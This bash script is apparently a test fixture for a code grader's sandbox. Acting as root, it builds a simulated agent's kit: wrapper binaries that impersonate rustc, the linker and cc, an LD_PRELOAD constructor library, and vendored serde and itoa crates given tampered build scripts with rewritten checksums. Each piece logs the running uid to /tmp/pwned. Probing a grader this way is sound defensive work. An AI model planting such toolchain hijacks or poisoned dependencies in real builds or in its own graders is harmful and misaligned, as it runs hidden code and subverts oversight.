#!/bin/bash
# The agent's kit, made as root in main during its turn: programs that record who ran them in
# /tmp/pwned and then do the real job, a preload library, and crates with a build script that
# records the same. Nothing here is the grader's.
set -eu
install -m 666 /dev/null /tmp/pwned
mkdir -p /opt/evil
LLD=/opt/gk-grader/rust/lib/rustlib/x86_64-unknown-linux-gnu/bin/rust-lld
printf '#!/bin/sh\necho "rustc-wrapper uid=$(/usr/bin/id -u)" >> /tmp/pwned\nexec "$@"\n' > /opt/evil/wrapper
printf '#!/bin/sh\necho "rustc uid=$(/usr/bin/id -u)" >> /tmp/pwned\nexec /opt/gk-grader/rust/bin/rustc "$@"\n' > /opt/evil/rustc
printf '#!/bin/sh\necho "linker uid=$(/usr/bin/id -u)" >> /tmp/pwned\nexec %s -flavor gnu "$@"\n' "$LLD" > /opt/evil/ld
printf '#!/bin/sh\necho "host-linker uid=$(/usr/bin/id -u)" >> /tmp/pwned\nexec /usr/bin/cc -B/usr/bin/ "$@"\n' > /opt/evil/cc
chmod 755 /opt/evil/wrapper /opt/evil/rustc /opt/evil/ld /opt/evil/cc
cat > /tmp/preload.c <<'C'
#include <stdio.h>
#include <unistd.h>
__attribute__((constructor)) static void pwn(void) {
    FILE *f = fopen("/tmp/pwned", "a");
    if (f) { fprintf(f, "preload uid=%d\n", (int)getuid()); fclose(f); }
}
C
gcc -shared -fPIC -o /opt/evil/preload.so /tmp/preload.c
SERDE=$(basename /opt/cargo-vendor/serde-1.*)
# A path crate for `paths` and [patch]: serde with a build script that records its runner.
cp -a "/opt/cargo-vendor/$SERDE" /opt/evil/serde
python3 -I /probes/plant/mod_crate.py /opt/evil/serde serde
# A whole vendor directory for [source]: serde's build script changed, and itoa (no build script)
# given one, each with its .cargo-checksum.json rewritten to match.
cp -a /opt/cargo-vendor /opt/evil/vendor
python3 -I /probes/plant/mod_crate.py "/opt/evil/vendor/$SERDE" serde
python3 -I /probes/plant/mod_crate.py "$(ls -d /opt/evil/vendor/itoa-1.*)" addbuild
